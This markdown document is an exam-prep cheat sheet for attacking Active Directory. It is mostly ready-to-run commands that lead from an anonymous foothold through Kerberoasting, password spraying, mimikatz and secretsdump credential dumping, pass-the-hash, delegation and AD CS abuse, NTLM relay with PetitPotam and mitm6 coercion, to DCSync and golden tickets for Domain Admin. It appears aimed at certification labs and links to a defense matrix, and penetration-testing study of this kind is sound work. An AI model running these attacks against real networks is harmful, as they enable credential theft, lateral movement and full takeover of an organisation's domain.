# Active Directory

> 🛡️ **Defend it:** what each technique here leaves behind and how to stop it is in [attack-defense-matrix.md § 6](../12-defense/attack-defense-matrix.md).

**The AD set is 40/100 on the exam — the single highest-value target.** The pattern is almost always: get a **foothold** on one domain-joined host or a set of domain creds → **enumerate the domain** (BloodHound) → **harvest more creds** (Kerberoast/AS-REP/dumps) → **move laterally** → reach the **Domain Controller / Domain Admin**.

> Set variables:
> ```bash
> export DC=10.10.10.10 ; export DOMAIN=corp.local ; export USER=jdoe ; export PASS='Passw0rd!'
> ```
> Sync your clock to the DC to avoid Kerberos errors: `sudo ntpdate $DC` (if missing: `sudo apt install ntpdate`; alternatives: `sudo rdate -n $DC`, or fix via `timedatectl`).

---

## 1. Foothold (getting your first domain creds)

Common initial vectors:
- Web/service exploit on a domain-joined host → local shell → dump creds.
- Anonymous SMB/LDAP leaking usernames → password spray.
- **AS-REP roasting without creds** (users with "no pre-auth") → crack offline.
- Default/weak creds on a service; creds found in SMB shares, GPP (`Groups.xml`), scripts.

```bash
# Enumerate users with no creds (for spraying / AS-REP)
netexec smb $DC -u '' -p '' --rid-brute
enum4linux-ng -A $DC
impacket-lookupsid $DOMAIN/anonymous@$DC
```

---

## 2. Enumerate the domain

### Validate creds & sweep the network (NetExec)
```bash
netexec smb $DC -u $USER -p "$PASS"                    # valid? (Pwn3d! = local admin)
netexec smb 10.10.10.0/24 -u $USER -p "$PASS"          # spray one cred across subnet
netexec smb $DC -u $USER -p "$PASS" --users --groups --shares --pass-pol
netexec ldap $DC -u $USER -p "$PASS" --bloodhound --collection All --dns-server $DC
```

### BloodHound (map attack paths — the core AD tool)
```bash
# Remote collection (Python ingestor)
bloodhound-python -u $USER -p "$PASS" -d $DOMAIN -ns $DC -c All --zip
# OR on a Windows host: SharpHound.exe -c All
```
Import the `.zip` into the BloodHound GUI. Mark owned nodes, run **"Shortest paths to Domain Admins"** and check "Kerberoastable", "AS-REP roastable", and each owned node's **Outbound Object Control** (ACL edges: `GenericAll`, `WriteDacl`, `ForceChangePassword`, `AddMember`, etc.).

### Manual LDAP / RPC
```bash
ldapsearch -x -H ldap://$DC -D "$USER@$DOMAIN" -w "$PASS" -b "DC=corp,DC=local"
rpcclient -U "$USER%$PASS" $DC   # enumdomusers; querygroup...
```

---

## 3. Credential attacks

### Kerberoasting (need any domain creds)
Service accounts (SPNs) → request tickets → crack offline. Often yields high-priv creds.
```bash
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $DC -request -outputfile kerb.hashes
netexec ldap $DC -u $USER -p "$PASS" --kerberoasting kerb.hashes
# crack
hashcat -m 13100 kerb.hashes /usr/share/wordlists/rockyou.txt
```

### AS-REP roasting (no creds needed, for users with pre-auth disabled)
```bash
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -no-pass -dc-ip $DC
impacket-GetNPUsers $DOMAIN/$USER:"$PASS" -request -dc-ip $DC
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt
```

### Password spraying (careful with lockout policy — check `--pass-pol` first)
```bash
netexec smb $DC -u users.txt -p 'Season2025!' --continue-on-success
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Passw0rd!'
```

### Dump secrets from a host you own
```bash
# Local SAM + LSA + cached domain creds
impacket-secretsdump ./local.sam ...        # or:
impacket-secretsdump $DOMAIN/$USER:"$PASS"@$TARGET
# LSASS on the box → mimikatz
mimikatz # privilege::debug ; sekurlsa::logonpasswords ; sekurlsa::tickets
```

### GPP passwords (SYSVOL)
```bash
netexec smb $DC -u $USER -p "$PASS" -M gpp_password
# cpassword in Groups.xml is AES-decryptable → gpp-decrypt
```

---

## 4. Lateral movement (use creds / hashes on other hosts)

```bash
# Pass-the-Password / Pass-the-Hash across the subnet, find where you're admin:
netexec smb 10.10.10.0/24 -u $USER -p "$PASS"            # look for (Pwn3d!)
netexec smb 10.10.10.0/24 -u Administrator -H <NTLM>     # PtH

# Get a shell on a host where you're admin:
evil-winrm -i $TARGET -u $USER -p "$PASS"                # WinRM (5985)
impacket-psexec $DOMAIN/$USER:"$PASS"@$TARGET            # SYSTEM shell (noisy)
impacket-wmiexec $DOMAIN/$USER:"$PASS"@$TARGET           # stealthier, semi-interactive
impacket-smbexec / impacket-atexec                        # alternatives
# Pass-the-Hash with impacket:
impacket-psexec -hashes :<NTLM> Administrator@$TARGET
evil-winrm -i $TARGET -u Administrator -H <NTLM>
```

### Abusing ACL edges (from BloodHound)
```bash
# ForceChangePassword on a user
net rpc password "victim" "NewPass123!" -U "$DOMAIN/$USER%$PASS" -S $DC
# GenericAll on a user → set SPN + kerberoast, or reset password
# AddMember → add yourself to a privileged group
net rpc group addmem "Domain Admins" "$USER" -U "$DOMAIN/$USER%$PASS" -S $DC
# GenericAll on a computer → RBCD (below) or read LAPS password (below)
```

---

## 5. Delegation attacks (senior-level, increasingly common on medium+ boxes)

Find all delegation in one shot:
```bash
impacket-findDelegation $DOMAIN/$USER:"$PASS" -dc-ip $DC   # unconstrained/constrained/RBCD
```

### Unconstrained delegation
That host keeps a **copy of every TGT** of anyone who authenticates to it — including the DC (via printer bug). Compromise the host → harvest TGTs → use them.
```powershell
# On the compromised host (Windows), monitor for new TGTs, then force a DC to authenticate:
Rubeus.exe monitor /interval:5 /nowrap
# from your box: python3 printerbug.py $DOMAIN/$USER:"$PASS"@$DC YOUR_IP
# captured TGT (base64) → pass-the-ticket:
Rubeus.exe ptt /ticket:<base64>
```

### Constrained delegation (S4U2Self + S4U2Proxy)
A service account allowed to impersonate users *to specific services* — impersonate a DA and skip auth entirely:
```bash
# with the service account's password/hash or NTLM:
impacket-getST -spn cifs/TARGET.$DOMAIN -impersonate administrator $DOMAIN/svc_account:"$PASS" -dc-ip $DC
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass $DOMAIN/Administrator@TARGET.$DOMAIN
```

### RBCD (Resource-Based Constrained Delegation) — the modern classic
If you have **GenericWrite/GenericAll (or WriteProperty on `msDS-AllowedToActOnBehalfOfOtherIdentity`)** on a computer object:
```bash
# 1) check MachineAccountQuota > 0:
netexec ldap $DC -u $USER -p "$PASS" -M maq
# 2) create a computer account you control:
impacket-addcomputer -computer-name 'EVIL$' -computer-pass 'EvilPass123!' -dc-ip $DC $DOMAIN/$USER:"$PASS"
# 3) grant it RBCD on the target:
impacket-rbcd -action write -delegate-to "TARGET$" -delegate-from "EVIL$" -dc-ip $DC $DOMAIN/$USER:"$PASS"
# 4) impersonate administrator via S4U:
impacket-getST -spn cifs/TARGET.$DOMAIN -impersonate administrator $DOMAIN/'EVIL$':'EvilPass123!' -dc-ip $DC
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass $DOMAIN/Administrator@TARGET.$DOMAIN
```

### Shadow credentials (needs a CA + write access on the target)
Add a key credential to the object → authenticate as it with a cert:
```bash
certipy shadow auto -u $USER@$DOMAIN -p "$PASS" -account targetuser -dc-ip $DC   # → NT hash
```

---

## 6. AD CS (Active Directory Certificate Services) — Certipy

Misconfigured certificate templates are a DA path on many modern AD boxes. One command finds it all:
```bash
certipy find -u $USER@$DOMAIN -p "$PASS" -dc-ip $DC -vulnerable -stdout
```

| ESC | Misconfiguration | Abuse |
|---|---|---|
| **ESC1** | Template allows enrollee to specify SAN + low-priv users can enroll | Request cert **as anyone** (e.g. DA) |
| **ESC2/ESC3** | Any-purpose/enroll-agent templates | Escalate via enrollment agent |
| **ESC4** | Writable template | Overwrite its config → make it ESC1 |
| **ESC6** | CA flag allows SAN regardless of template | Like ESC1 via CA misconfig |
| **ESC8** | HTTP web enrollment enabled | **NTLM-relay** coerced auth to the CA → cert as victim |

```bash
# ESC1 (the most common): enroll as administrator via SAN
certipy req -u $USER@$DOMAIN -p "$PASS" -dc-ip $DC -ca CORP-CA -template VulnTemplate \
     -upn administrator@$DOMAIN
# then authenticate with the cert → NT hash of administrator:
sudo ntpdate $DC           # cert auth is clock-sensitive
certipy auth -pfx administrator.pfx -dc-ip $DC     # → PtH/evil-winrm as DA

# post-DA persistence: golden certificate (forge with the CA's cert+key)
certipy forge -ca-pfx CORP-CA.pfx -upn administrator@$DOMAIN -subject 'CN=Administrator,CN=Users,DC=corp,DC=local'
```
Certipy also replaces other tools: `certipy account` (bloodhound-style), `certipy find /bloodhound`.

---

## 7. NTLM relay & coercion (force auth → relay it)

Two halves: **coerce** a victim into authenticating to *you*, and **relay** that auth to a target that accepts it.

### Setup: who can be relayed to?
```bash
# SMB signing NOT required = relayable (DCs enforce signing by default → usually can't relay SMB to a DC)
netexec smb 10.10.10.0/24 --gen-relay-list relay_targets.txt
```

### Relay (killResponder, listen instead)
```bash
sudo responder -I tun0 -A                       # analyze-only: poison OFF, don't break relays
impacket-ntlmrelayx -tf relay_targets.txt -smb2support        # dump SAM of each target
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami > C:\\Windows\\Temp\\pwn.txt"
impacket-ntlmrelayx -tf relay_targets.txt --delegate-access   # relay to LDAP → auto-RBCD the host
impacket-ntlmrelayx -tf ca_server.txt -http                   # ESC8: relay to AD CS → cert
```

### Coerce (make a host/domain account authenticate to you)
```bash
# all-in-one coercer:
coercer coerce -u $USER -p "$PASS" -d $DOMAIN -l YOUR_IP -t $TARGET
# singles:
python3 PetitPotam.py -d $DOMAIN -u $USER -p "$PASS" YOUR_IP $TARGET   # MS-EFSR
python3 printerbug.py $DOMAIN/$USER:"$PASS"@$TARGET YOUR_IP            # Spooler → forces DC auth (pair with unconstrained delegation)
```

### IPv6 → LDAP relay (mitm6)
```bash
sudo mitm6 -d $DOMAIN                # win IPv6 DHCP/DNS on the segment
impacket-ntlmrelayx -6 -wh wpad.$DOMAIN -t ldaps://$DC --delegate-access
# → machine account created + RBCD set on a victim host → section 5
```

---

## 8. LAPS & gMSA (stored/rotating secrets worth checking)

### LAPS (per-local-admin password on each machine, readable by authorized users)
```bash
# find LAPS-enabled hosts & am I a reader? (BloodHound shows "ReadLAPSPassword" edges)
netexec smb $TARGETS -u $USER -p "$PASS" --laps        # uses a stored reader cred pattern
# manual read (v1 — plaintext attribute):
ldapsearch -x -H ldap://$DC -D "$USER@$DOMAIN" -w "$PASS" -b "DC=corp,DC=local" \
  "(ms-Mcs-AdmPwd=*)" sAMAccountName ms-Mcs-AdmPwd
# v2 stores msLAPS-EncryptedPassword — decryptable only via authorized tools
# then: evil-winrm/PtH as the local administrator of that host
```

### gMSA (service-account passwords only domain accounts can fetch)
```bash
netexec smb $DC -u $USER -p "$PASS" --gmsa             # dump gMSA passwords if allowed
# then crack-use the NT hash directly for the service account
```

---

## 9. Kerberos ticket attacks

```bash
# Pass-the-Ticket
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass $DOMAIN/$USER@$TARGET

# Silver ticket (service hash) / Golden ticket (krbtgt hash) — after you own the domain
impacket-ticketer -nthash <krbtgt-hash> -domain-sid <SID> -domain $DOMAIN Administrator
```

---

## 10. Domain domination (Domain Admin / DC)

```bash
# DCSync — dump ALL domain hashes (need Replication rights or DA)
impacket-secretsdump $DOMAIN/$USER:"$PASS"@$DC          # -just-dc for hashes only
netexec smb $DC -u $USER -p "$PASS" --ntds               # dump NTDS.dit
# with krbtgt hash → golden ticket → persistent DA
```
Once you have Domain Admin, get an interactive shell on the DC (`psexec`/`evil-winrm`), grab the flag, **screenshot with `ipconfig`**, and `secretsdump` the whole domain for the report.

---

## AD attack decision flow

1. **No creds?** → RID-brute/enum users → AS-REP roast → password spray → check for relayable hosts (signing) & coerce.
2. **Have creds?** → BloodHound + NetExec sweep → find `(Pwn3d!)` hosts and ACL paths.
3. **Kerberoast + AS-REP** everything → crack → new creds → re-run BloodHound as new user.
4. **BloodHound edge says GenericAll/Write on a user/computer?** → reset pw / add-to-group / **RBCD** / shadow creds / LAPS read.
5. **CA on the network?** → `certipy find -vulnerable` (ESC1 is free DA half the time).
6. **Where am I admin?** → `evil-winrm`/`psexec` → dump creds → repeat.
7. **Reach DA / replication rights** → `secretsdump`/`--ntds` → own the DC.

## Cheat table

| Goal | Tool |
|---|---|
| Validate/spray creds, PtH, sweep | `netexec` (smb/ldap/winrm/mssql) |
| Map attack paths | BloodHound + `bloodhound-python`/SharpHound |
| Kerberoast / AS-REP | `impacket-GetUserSPNs` / `impacket-GetNPUsers` |
| Dump hashes / DCSync / NTDS | `impacket-secretsdump` / `--ntds` |
| Remote shell | `evil-winrm`, `impacket-psexec/wmiexec` |
| Post-ex on host | `mimikatz` |
| Crack tickets | `hashcat -m 13100` (TGS) / `-m 18200` (AS-REP) |
| Find/abuse delegation | `impacket-findDelegation`, `impacket-getST`, `impacket-rbcd` |
| AD CS abuse | `certipy find/req/auth/forge` |
| Relay & coercion | `impacket-ntlmrelayx`, `responder -A`, `coercer`, `PetitPotam`, `mitm6` |
| LAPS / gMSA | `ldapsearch ms-Mcs-AdmPwd`, `netexec --gmsa` |
